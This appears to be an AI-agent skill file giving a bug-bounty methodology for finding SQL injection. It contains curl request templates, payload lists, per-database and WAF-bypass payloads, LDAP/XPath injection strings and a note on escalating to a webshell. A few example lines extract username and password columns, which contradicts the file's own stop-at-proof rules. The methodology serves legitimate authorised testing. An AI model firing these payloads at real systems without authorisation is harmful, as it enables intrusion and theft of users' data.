---
name: hunt-sqli
description: SQL injection — error-based, blind, union, time-based, WAF bypass. Must demonstrate data extraction or impact.
---

# SQLI HUNTING — 3 BULLETS MAX

**Core:** SQL syntax injected by attacker is interpreted by database.

## STOP AT PROOF — READ BEFORE EXTRACTING ANYTHING

Injection is the bug; the database contents are not the trophy. The
proof target is always the **minimum** that demonstrates access:

1. Engine and version (`version()` / `@@VERSION` / `banner`).
2. Current database name and current user (`current_database()`,
   `DATABASE()`, `DB_NAME()`).
3. **One row** from one sensitive table — ideally a row belonging to
   your own test account. One row proves the read primitive completely.

**Never dump credential tables.** Do not extract password hashes,
session tokens, API keys or other users' personal data beyond the
single proof row, and do not run bulk extraction (`sqlmap --dump`,
`--dump-all`, unbounded `UNION` over user tables). Mass extraction is
the most common way a valid finding becomes a program-rules violation
or a legal problem, and it adds zero severity: triagers pay for the
demonstrated primitive, not the row count.

**Escalation restraint.** Write primitives (`INTO OUTFILE`, stacked
`UPDATE`/`INSERT`, `xp_cmdshell`, `COPY … TO PROGRAM`) are demonstrated
only when the program rules explicitly allow that class of action
*and* the proof genuinely requires it — and then only against a
disposable object you created (your own row, your own uploaded file),
reverted immediately. Default posture: read-only proof, stop, report.

**If bulk data comes back accidentally** (a broad query, a verbose
error), stop querying, do not page through it, and note the exposure
in the report without reproducing real records. Use bounded queries
(`LIMIT 1`, explicit columns) from the first extraction attempt so
this cannot happen by surprise.

## DIFFERENTIAL
```bash
# Normal
curl -s "https://target.com/api/users?id=1"
# Error trigger
curl -s "https://target.com/api/users?id=1'"
# Boolean true (should match baseline)
curl -s "https://target.com/api/users?id=1'+AND+1=1--"
# Boolean false (should differ)
curl -s "https://target.com/api/users?id=1'+AND+1=0--"
```

## PAYLOADS
```
Detection: ' OR '1'='1  ' OR 1=1--  ' UNION SELECT NULL--
Union: ' UNION SELECT username,password FROM users--
Blind: ' AND SLEEP(5)--  ' AND IF(1=1,SLEEP(5),0)--
Error: ' AND extractvalue(1,concat(0x7e,(SELECT version()),0x7e))--
WAF: /*!50000SELECT*/  SE/**/LECT  SeLeCt  %27 OR %271%27=%271
```

## DATA EXTRACTION
```bash
curl -s "https://target.com/api/users?id=' UNION SELECT @@version,NULL,NULL--"
curl -s "https://target.com/api/users?id=' UNION SELECT table_name,NULL FROM information_schema.tables--"
curl -s "https://target.com/api/users?id=' UNION SELECT username,password FROM users--"
```

## THE LADDER — DETECTION IS NOT THE FINDING

Walk the rungs in order; do not stop at the first error message, and
do not skip to bulk tooling before the manual rungs are proven:

1. **Detect.** Error differential (a DBMS error string names the
   engine — fingerprint it before choosing payloads) or boolean
   differential.
2. **Interpret the boolean.** A working `' OR '1'='1` that changes
   the result set (more rows than the baseline query) IS injection
   evidence — record the row counts. An uninterpreted full-table
   response is a missed finding, not a negative.
3. **Column count.** `ORDER BY n` bisection, or `UNION SELECT NULL`
   with a growing NULL list, until the error disappears. A malformed
   UNION (`near "UNION": syntax error`) means the shape is wrong —
   fix the shape (count, comment terminator, quote balance) before
   concluding anything.
4. **UNION extraction.** One proof row per the STOP-AT-PROOF rules
   above: engine version, then a single row from a sensitive table.
5. **Blind fallback.** No UNION channel → boolean blind; no boolean
   channel → timing (see BLIND EXTRACTION DISCIPLINE).
6. **sqlmap handoff.** Only after the manual rungs: save the exact
   working request to a file and hand it to `sqlmap -r <file>` with
   the proven injection point marked — never let the tool re-discover
   from zero what you already proved by hand.

## CHAINS
```
SQLi read → data breach → High
SQLi write → data manipulation → Critical
SQLi INTO OUTFILE → webshell → RCE → Critical
```

## PER-DBMS PAYLOADS (the section above is MySQL-only — match the engine first)

Fingerprint before firing: error strings, `version()` equivalents, comment styles (`-- ` needs a trailing space in MySQL, `#` is MySQL-only, PostgreSQL/Oracle want `--`).

```
PostgreSQL:  ' AND pg_sleep(5)--            version: version()
             ' UNION SELECT current_database(),version()--
             Stacked: '; SELECT pg_sleep(5)--   (many drivers allow it)
             COPY/program: only via stacked queries + superuser — claim carefully
MSSQL:       ' WAITFOR DELAY '0:0:5'--      version: @@VERSION
             ' UNION SELECT DB_NAME(),@@VERSION--
             xp_cmdshell needs stacked + sysadmin; error: ' AND 1=CONVERT(int,@@VERSION)--
Oracle:      ' AND DBMS_PIPE.RECEIVE_MESSAGE('a',5)=1--   (blind timing)
             ' UNION SELECT banner,NULL FROM v$version--
SQLite:      ' AND (SELECT 1 FROM (SELECT sleep... -- no sleep(): use heavy queries
             (LIKE/RANDOMBLOB timing), sqlite_version()
```

## BLIND EXTRACTION DISCIPLINE
- Boolean oracle first (true/false pair that tracks your condition), timing only when no boolean channel exists — timing is noisy and slow; confirm with 3 repetitions and a control.
- Extract schema before data, one character class at a time (charset narrowing with `<`/`>` comparisons beats per-character equality).
- Prove impact with the *minimum* data: version + one row of a sensitive table's structure, not a dump. Programs pay for demonstrated access, and mass extraction can violate program rules.

## ORM & FRAMEWORK SEAMS
- ORMs block value injection but leak *operator* injection: Sequelize/Prisma/Django `__gt`/`__contains`/`where` objects built from request JSON (`{"where":{"id":{"gt":0}}}`), Rails strong-params bypass via nested hashes, TypeORM `find({ where: req.query })`.
- Sort/order parameters: `ORDER BY` column names can't be bound parameters — `?sort=(CASE WHEN (SELECT ...) THEN id ELSE name END)` is a blind oracle hiding in list endpoints.
- Raw-query escape hatches: `knex.raw`, `sequelize.query`, Django `.extra()`/`.raw()`, Prisma `$queryRawUnsafe` with template concatenation — grep for them in any source-available program.
- LIKE wildcards: `%`/`_` in search = data oracle over time and a DoS seam; ESCAPE handling differences between app filter and DB.

## SECOND-ORDER SQLi
Input stored safely (parameterized INSERT) then concatenated later into an admin/report/export query. Candidates: usernames, display names, addresses, coupon codes — anything displayed back in back-office tooling. Register `a' OR '1'='1` -shaped *profile data* on your own account and exercise every flow that reads it (search, export, invoice, admin lookup).

## LDAP / XPATH INJECTION (directory & XML query siblings)
```
LDAP:  user=*  pass=*            -> first-entry auth bypass in naive filters
       (&(uid=USER)(pass=PASS)) with USER = admin)(|(uid=*  breaks the filter tree
       Blind: (uid=admin)(|(password=A*)  style prefix oracles where attrs are compared
XPath: ' or '1'='1   /  ' or count(parent::*[position()=1])=1 or '  in XML-backed auth/config lookups
```
Same differential discipline: a true/false pair tracking your operator, not the value.

## WAF BYPASS ORDER OF ESCALATION
Case/whitespace variants -> inline comments (`/**/`, MySQL versioned `/*!50000...*/`) -> encoding (double URL, Unicode) -> equivalent syntax (`&&`/`||`, `LIKE`/`REGEXP`, char()/concat assembly) -> change the *channel* (JSON body vs querystring vs header parsers often sit behind different WAF rules).

---

## FIXTURES AND CONTROLS — SET UP BEFORE INJECTING

1. **Your own rows are the proof targets.** Create two controlled
   accounts and, where the app allows it, a record with a unique
   canary value (a display name, note or SKU you can recognise in
   output). Extraction proof reads *your* row back through the
   injection; other users' rows are never the demonstration.
2. **Baselines per parameter.** For every candidate parameter record
   the clean response: status, body length/hash, row count, and
   timing distribution over ~5 requests. Blind work is only as good
   as the baseline it is compared against.
3. **Session and scope check.** Injection testing stays inside the
   program's rules for automated tooling and request volume; note
   the rate you will use and keep timing payloads (5s sleeps ×
   hundreds of requests) inside it.

## DIFFERENTIAL — DECIDE THE CHANNEL BEFORE EXTRACTING

Work the channels in this order; stop at the first that tracks your
condition reliably:

| Channel | True/false pair | When to use |
| --- | --- | --- |
| Error | Syntax error vs clean response, or error text carrying a value (`extractvalue`, cast errors) | Errors are reflected — fastest confirmation |
| Content (boolean) | `AND 1=1` response equals baseline, `AND 1=0` differs (rows, length, hash) | Default channel; one bit per request |
| UNION content | Injected row appears in the result set | Column count/type match found; direct read of the proof minimum |
| Time | `SLEEP(5)`/equivalent tracks the condition across 3 repetitions with a no-sleep control | No content or error difference exists |
| Out-of-band | DNS/HTTP callback carries the value | Last resort, and only where program rules permit callbacks |

Worked boolean example (id parameter, baseline returns one user):

```bash
# Baseline — 200, 1 record, 312 bytes
curl -s "https://target.com/api/users?id=1"
# True — must equal baseline
curl -s "https://target.com/api/users?id=1 AND 1=1"        # 200, 1 record, 312 bytes
# False — must differ
curl -s "https://target.com/api/users?id=1 AND 1=0"        # 200, 0 records, 41 bytes
# Oracle check — condition on a known fact (first char of current DB is 'a'..'m')
curl -s "https://target.com/api/users?id=1 AND SUBSTRING(DATABASE(),1,1)>'m'"
```

Worked UNION example (after column-count discovery with `ORDER BY`
or `NULL` padding, and the stop-at-proof limit applied):

```bash
# Version + database + user only — this is the whole proof payload set
curl -s "https://target.com/api/users?id=-1 UNION SELECT @@version,DATABASE(),USER()--"
# One row: your own canary record from the table you identified
curl -s "https://target.com/api/users?id=-1 UNION SELECT id,canary_col,NULL FROM notes WHERE owner='YOUR_TEST_USER' LIMIT 1--"
```

## FALSE-POSITIVE TRAPS

- **Type-cast errors are not injection.** `id=abc` producing a 500 on
  a numeric parameter usually means the app passed the string to the
  database and the *cast* failed — parameterized and safe. The
  differential pair, not the error, is the evidence.
- **WAF error pages:** a 403/block page on the quote payload and a
  normal page without it shows a filter, not a database. Bypass
  attempts come after a differential exists somewhere, not before.
- **LIKE wildcards:** `%` returning more rows in a search box is the
  documented behaviour of `LIKE`, not injection, unless you also
  show operator-level control (a boolean pair on a subquery).
- **Second-order mirages:** a stored quote that *displays* oddly in
  an admin panel is an encoding/XSS question until a query-context
  differential (true/false pair in the consuming flow) is shown.
- **Timing noise:** one slow response is weather, not a sleep.
  Require the delay to track the condition (true → slow, false →
  fast) across repetitions, with a same-size control payload.
- **Error text from the framework:** ORM validation errors quoting
  your input back look like database errors; check whether the text
  is a driver error (with SQLSTATE/driver markers) or app-level
  validation.

## IMPACT FRAMING

- **Read primitive, proof minimum shown:** frame by the data class
  of the table you demonstrated (credentials/session tables →
  Critical path; your own canary in a low-sensitivity table → state
  the class honestly and note the same query shape reaches the
  sensitive tables only if you verified the table list, per
  stop-at-proof).
- **Auth-context injection** (login query): bypass demonstrated by
  logging in as your second test account — frame as authentication
  bypass, not generic data read.
- **Write primitive:** claimed only when demonstrated on your own
  disposable row and reverted; a write *shape* in a payload list is
  not a write finding.
- **Blind-only channels** carry the same severity as content
  channels once the oracle is proven — the channel is slower, the
  access is identical. Say which channel and its request cost.

## REPORTING CHECKLIST

```
[ ] Stop-at-proof respected: version, database, user, one own row;
    no credential-table dump anywhere in the evidence
[ ] Engine fingerprinted from evidence (errors, version function)
[ ] Baseline recorded (status, length/hash, row count, timing)
[ ] Differential pair shown for the channel used; oracle tracks a
    known fact before any extraction claim
[ ] Exact payloads and raw responses attached, with the injected
    parameter and its normal value identified
[ ] False positives excluded: cast errors, WAF pages, LIKE
    behaviour, timing noise (repetitions + control)
[ ] Write/RCE claims, if any: program rules cited, disposable
    fixture only, change reverted
[ ] Fix stated: parameterized queries/prepared statements for the
    sink; allowlist for ORDER BY and identifiers, which cannot be
    bound parameters
```

## CHAIN HANDOFFS

- Credentials or session material *shape* identified (not dumped) →
  stop; the finding stands alone. Any use of real credentials is out
  of scope unless the program explicitly authorises it — hand the
  escalation question to `chain-reasoning` as a conditional edge.
- Injection inside an authenticated object endpoint → note the
  actor/tenant context for `hunt-idor` correlation (same sink often
  skips both checks).
- ORM operator injection discovered instead → `hunt-nosql` /
  `hunt-api`; LDAP/XPath differentials → the sibling sections above
  and `hunt-auth-bypass` when the sink is a login.
